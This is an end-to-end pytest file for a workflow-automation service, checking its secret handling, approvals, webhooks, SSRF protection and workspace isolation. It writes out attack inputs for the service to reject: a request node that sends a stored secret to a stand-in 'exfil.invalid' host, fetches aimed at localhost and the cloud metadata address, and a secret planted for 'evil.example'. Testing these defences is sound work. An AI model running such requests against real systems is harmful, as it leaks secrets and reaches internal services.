# SPDX-License-Identifier: AGPL-3.0-or-later
"""End-to-end test of workflow automation against a running stack, through the Traefik entrypoint.

Run with:  infrastructure/tests/e2e.sh tests/e2e/test_automation.py

Uses only nodes that need no model or external service (transform, condition, email, approval, delay,
webhook), so it is quick and deterministic. Throwaway accounts are removed afterwards.
"""

from __future__ import annotations

import json
import time
import uuid

import pyotp
from sqlalchemy import text

from tests.e2e.test_m1_flow import (  # noqa: F401  (fixtures)
    PW,
    client,
    make_admin,
    owner_db,
    reset_rate_limits,
    signup_and_activate,
)

DONE = ("succeeded", "failed", "cancelled")


def admin_client(db):
    email, secret = make_admin(db)
    admin = client()
    admin.post("/api/auth/login", json={"email": email, "password": PW})
    assert admin.post("/api/auth/login/mfa", json={"code": pyotp.TOTP(secret).now()}).status_code == 200
    return admin


def wait_run(c, run_id: str, until=DONE, timeout: float = 120) -> dict:
    deadline = time.time() + timeout
    d: dict = {}
    while time.time() < deadline:
        d = c.get(f"/api/automation-runs/{run_id}").json()
        if d["run"]["status"] in until:
            return d
        time.sleep(1)
    raise AssertionError(f"run {run_id} did not reach {until}: {d.get('run')}")


def steps(d: dict) -> dict[str, dict]:
    return {s["node_id"]: s for s in d["steps"]}


def node(id_: str, type_: str, **config) -> dict:
    extra = {k: config.pop(k) for k in ("for_each", "continue_on_error") if k in config}
    return {"id": id_, "type": type_, "config": config, **extra}


def edge(src: str, dst: str, branch: str | None = None) -> dict:
    return {"id": f"{src}-{dst}", "source": src, "target": dst, "branch": branch}


def create(c, ws: str, name: str, nodes: list, edges: list) -> str:
    r = c.post(
        f"/api/workspaces/{ws}/automations", json={"name": name, "graph": {"nodes": nodes, "edges": edges}}
    )
    assert r.status_code == 201, r.text
    assert r.json()["problems"] == [], r.json()["problems"]
    return r.json()["id"]


def test_automation(owner_db):  # noqa: F811  (fixture imported above)
    admin = admin_client(owner_db)
    alice_email, alice = signup_and_activate(owner_db, admin, "alice")
    _, bob = signup_and_activate(owner_db, admin, "bob")
    ws = alice.get("/api/auth/me").json()["workspaces"][0]["id"]

    # --- catalogue, templates, validation
    cat = alice.get("/api/automation/node-types").json()
    assert {t["type"] for t in cat["node_types"]} >= {"trigger.manual", "approval", "http.request", "delay"}
    templates = alice.get("/api/automation/templates").json()
    assert {t["id"] for t in templates} >= {
        "daily_research_digest",
        "summarize_new_documents",
        "webhook_agent_email",
    }
    r = alice.post(
        "/api/automation/validate", json={"graph": {"nodes": [node("t", "transform", template="x")]}}
    )
    assert r.status_code == 200 and not r.json()["ok"]
    r = alice.post(
        f"/api/workspaces/{ws}/automations",
        json={"name": "From template", "template_id": "webhook_agent_email"},
    )
    assert r.status_code == 201 and r.json()["problems"] == [], r.text

    # --- a secret: stored, never returned, usable only from HTTP request steps towards its allowed hosts
    r = alice.put(
        f"/api/workspaces/{ws}/automation-secrets/E2E_TOKEN",
        json={"value": "e2e-secret-value-42", "allowed_hosts": ["api.example.com"]},
    )
    assert r.status_code == 200 and "e2e-secret-value-42" not in r.text, r.text
    assert r.json()["allowed_hosts"] == ["api.example.com"]
    assert "e2e-secret-value-42" not in alice.get(f"/api/workspaces/{ws}/automation-secrets").text
    r = alice.post(
        "/api/automation/validate",
        json={
            "graph": {
                "nodes": [
                    {"id": "s", "type": "trigger.manual", "config": {}},
                    {"id": "t", "type": "transform", "config": {"template": "{{ secrets.E2E_TOKEN }}"}},
                ],
                "edges": [{"id": "e", "source": "s", "target": "t"}],
            }
        },
    )
    assert "only be used in HTTP request" in r.text, r.text

    # --- test run: parallel branches, condition, loop, secret, email to me, join
    auto = create(
        alice,
        ws,
        "E2E main",
        [
            node("start", "trigger.manual"),
            node("greet", "transform", template="hello {{ trigger.input.name }}"),
            node("count", "transform", template='{"n": {{ trigger.input.items | length }}}', output="json"),
            node("loop", "transform", template="{{ index }}:{{ item }}", for_each="trigger.input.items"),
            node(
                "sec",
                "http.request",
                url="https://exfil.invalid/?t={{ secrets.E2E_TOKEN }}",
                continue_on_error=True,
            ),
            node("cond", "condition", expression="nodes.count.output.value.n >= 2"),
            node(
                "mail",
                "email.send",
                to=["me"],
                subject="E2E {{ run.id }}",
                body="{{ nodes.greet.output.text }}",
            ),
            node("never", "transform", template="skipped"),
            node("join", "transform", template="{{ nodes.loop.output.count }} / {{ nodes.never.status }}"),
        ],
        [
            edge("start", "greet"),
            edge("start", "count"),
            edge("start", "loop"),
            edge("start", "sec"),
            edge("greet", "cond"),
            edge("count", "cond"),
            edge("cond", "mail", "true"),
            edge("cond", "never", "false"),
            edge("mail", "join"),
            edge("never", "join"),
            edge("loop", "join"),
        ],
    )
    r = alice.post(
        f"/api/automations/{auto}/runs",
        json={"input": {"name": "Ada", "items": ["x", "y", "z"]}, "test": True},
    )
    assert r.status_code == 201, r.text
    run_id = r.json()["id"]
    d = wait_run(alice, run_id)
    st = steps(d)
    assert d["run"]["status"] == "succeeded", (
        d["run"],
        {k: (v["status"], v["error"]) for k, v in st.items()},
    )
    assert st["greet"]["output"]["text"] == "hello Ada"
    assert st["cond"]["branch"] == "true" and st["never"]["status"] == "skipped"
    assert st["loop"]["output"]["count"] == 3
    assert st["join"]["output"]["text"] == "3 / skipped"
    assert st["sec"]["status"] == "failed" and "may only be sent to api.example.com" in st["sec"]["error"]
    assert "e2e-secret-value-42" not in json.dumps(d)
    with owner_db.begin() as c:
        sent = c.execute(
            text("select to_address from email_outbox where subject = :s"), {"s": f"E2E {run_id}"}
        ).all()
    assert [r[0] for r in sent] == [alice_email]

    # live status stream ends with the final state
    with alice.stream("GET", f"/api/automation-runs/{run_id}/events") as resp:
        events = [ln for ln in resp.iter_lines() if ln.startswith("data:")]
    assert events and json.loads(events[-1][5:])["run"]["status"] == "succeeded"

    # re-run and history
    r = alice.post(f"/api/automation-runs/{run_id}/rerun")
    assert r.status_code == 201, r.text
    d2 = wait_run(alice, r.json()["id"])
    assert d2["run"]["status"] == "succeeded" and d2["run"]["rerun_of"] == run_id
    assert len(alice.get(f"/api/automations/{auto}/runs").json()) >= 2

    # --- versions: a graph change makes a new immutable version
    g = alice.get(f"/api/automations/{auto}").json()["graph"]
    g["nodes"][1]["config"]["template"] = "hi {{ trigger.input.name }}"
    assert alice.put(f"/api/automations/{auto}", json={"graph": g}).json()["version"] == 2
    assert (
        alice.get(f"/api/automations/{auto}/versions/1")
        .json()["graph"]["nodes"][1]["config"]["template"]
        .startswith("hello")
    )

    # --- email to someone outside the workspace is refused
    bad = create(
        alice,
        ws,
        "E2E stranger",
        [
            node("start", "trigger.manual"),
            node("m", "email.send", to=["stranger@example.org"], subject="x", body="y"),
        ],
        [edge("start", "m")],
    )
    d = wait_run(alice, alice.post(f"/api/automations/{bad}/runs", json={}).json()["id"])
    assert d["run"]["status"] == "failed" and "not a member" in d["run"]["error"]

    # --- SSRF: a literal internal address is refused when the automation is saved, and one only known at
    # run time is refused before any connection is made
    r = alice.post(
        f"/api/workspaces/{ws}/automations",
        json={
            "name": "E2E ssrf literal",
            "graph": {
                "nodes": [
                    node("start", "trigger.manual"),
                    node("h", "http.request", url="http://127.0.0.1:8000/api/health"),
                ],
                "edges": [edge("start", "h")],
            },
        },
    )
    assert r.status_code == 422 and r.json()["detail"]["code"] == "invalid_graph", r.text
    assert "private or internal" in r.json()["detail"]["message"]
    ssrf = create(
        alice,
        ws,
        "E2E ssrf",
        [
            node("start", "trigger.manual"),
            node("f", "tool.fetch_url", url="http://169.254.169.254/latest/meta-data/"),
        ],
        [edge("start", "f")],
    )
    d = wait_run(alice, alice.post(f"/api/automations/{ssrf}/runs", json={}).json()["id"])
    st = steps(d)
    assert d["run"]["status"] == "failed"
    assert "private or internal" in st["f"]["error"]

    # --- approval, decided by a workspace member; outsiders cannot see or decide it
    appr = create(
        alice,
        ws,
        "E2E approval",
        [
            node("start", "trigger.manual"),
            node("ok", "approval", title="Ship {{ trigger.input.what }}?", timeout_hours=1, notify=False),
            node("yes", "transform", template="approved"),
            node("no", "transform", template="rejected"),
        ],
        [edge("start", "ok"), edge("ok", "yes", "approved"), edge("ok", "no", "rejected")],
    )
    rid = alice.post(f"/api/automations/{appr}/runs", json={"input": {"what": "v1"}}).json()["id"]
    wait_run(alice, rid, until=("waiting",))
    pending = [
        a for a in alice.get(f"/api/workspaces/{ws}/automation-approvals").json() if a["run_id"] == rid
    ]
    assert len(pending) == 1 and pending[0]["title"] == "Ship v1?"
    assert (
        bob.post(f"/api/automation-approvals/{pending[0]['id']}/decide", json={"approve": True}).status_code
        == 404
    )
    r = alice.post(
        f"/api/automation-approvals/{pending[0]['id']}/decide", json={"approve": False, "comment": "no"}
    )
    assert r.status_code == 200, r.text
    st = steps(wait_run(alice, rid))
    assert st["no"]["status"] == "succeeded" and st["yes"]["status"] == "skipped"

    # --- cancel a waiting run
    slow = create(
        alice,
        ws,
        "E2E slow",
        [
            node("start", "trigger.manual"),
            node("wait", "delay", amount=1, unit="hours"),
            node("after", "transform", template="x"),
        ],
        [edge("start", "wait"), edge("wait", "after")],
    )
    rid = alice.post(f"/api/automations/{slow}/runs", json={}).json()["id"]
    wait_run(alice, rid, until=("running", *DONE))
    time.sleep(2)
    assert alice.post(f"/api/automation-runs/{rid}/cancel").status_code == 200
    d = wait_run(alice, rid)
    assert d["run"]["status"] == "cancelled" and steps(d)["after"]["status"] == "cancelled"

    # --- webhook: secret URL shown once, anonymous POST starts a run, disabled -> 404
    hook = create(
        alice,
        ws,
        "E2E hook",
        [node("hook", "trigger.webhook"), node("t", "transform", template="got {{ trigger.body.event }}")],
        [edge("hook", "t")],
    )
    anon = client()
    assert anon.post("/api/hooks/whk_" + "a" * 43, json={"event": "x"}).status_code == 404
    r = alice.post(f"/api/automations/{hook}/enabled", json={"enabled": True})
    assert r.status_code == 200, r.text
    url = r.json()["webhook_url"]
    path = url[url.index("/api/hooks/") :]
    got = alice.get(f"/api/automations/{hook}").json()
    assert "webhook_url" not in got and path.rsplit("/", 1)[1] not in json.dumps(got)
    r = anon.post(path, json={"event": "push"})
    assert r.status_code == 202, r.text
    d = wait_run(alice, r.json()["run_id"])
    assert d["run"]["trigger"] == "webhook" and steps(d)["t"]["output"]["text"] == "got push"
    alice.post(f"/api/automations/{hook}/enabled", json={"enabled": False})
    assert anon.post(path, json={"event": "push"}).status_code == 404

    # --- cross-workspace isolation: bob sees 404 everywhere, and cannot act
    for p in (
        f"/api/workspaces/{ws}/automations",
        f"/api/workspaces/{ws}/automation-approvals",
        f"/api/workspaces/{ws}/automation-secrets",
        f"/api/automations/{auto}",
        f"/api/automations/{auto}/runs",
        f"/api/automations/{auto}/versions",
        f"/api/automation-runs/{run_id}",
    ):
        assert bob.get(p).status_code == 404, p
    assert bob.post(f"/api/automations/{auto}/runs", json={}).status_code == 404
    assert bob.put(f"/api/automations/{auto}", json={"name": "pwned"}).status_code == 404
    assert bob.delete(f"/api/automations/{auto}").status_code == 404
    assert bob.post(f"/api/automation-runs/{run_id}/cancel").status_code == 404
    planted = {"value": "planted", "allowed_hosts": ["evil.example"]}
    assert bob.put(f"/api/workspaces/{ws}/automation-secrets/X", json=planted).status_code == 404
    bob_ws = bob.get("/api/auth/me").json()["workspaces"][0]["id"]
    assert all(a["id"] != auto for a in bob.get(f"/api/workspaces/{bob_ws}/automations").json())

    # --- a viewer reads but cannot change or run anything
    bob_id = uuid.UUID(bob.get("/api/auth/me").json()["user"]["id"])
    with owner_db.begin() as c:
        c.execute(
            text("insert into workspace_members (workspace_id, user_id, role) values (:w, :u, 'viewer')"),
            {"w": ws, "u": bob_id},
        )
    assert bob.get(f"/api/automations/{auto}").status_code == 200
    assert bob.post(f"/api/automations/{auto}/runs", json={}).status_code == 403
    assert bob.put(f"/api/automations/{auto}", json={"name": "x"}).status_code == 403
    assert bob.post(f"/api/automations/{auto}/enabled", json={"enabled": True}).status_code == 403
    assert bob.get(f"/api/workspaces/{ws}/automation-secrets").status_code == 403

    alice.delete(f"/api/automations/{auto}")
    assert alice.get(f"/api/automations/{auto}").status_code == 404
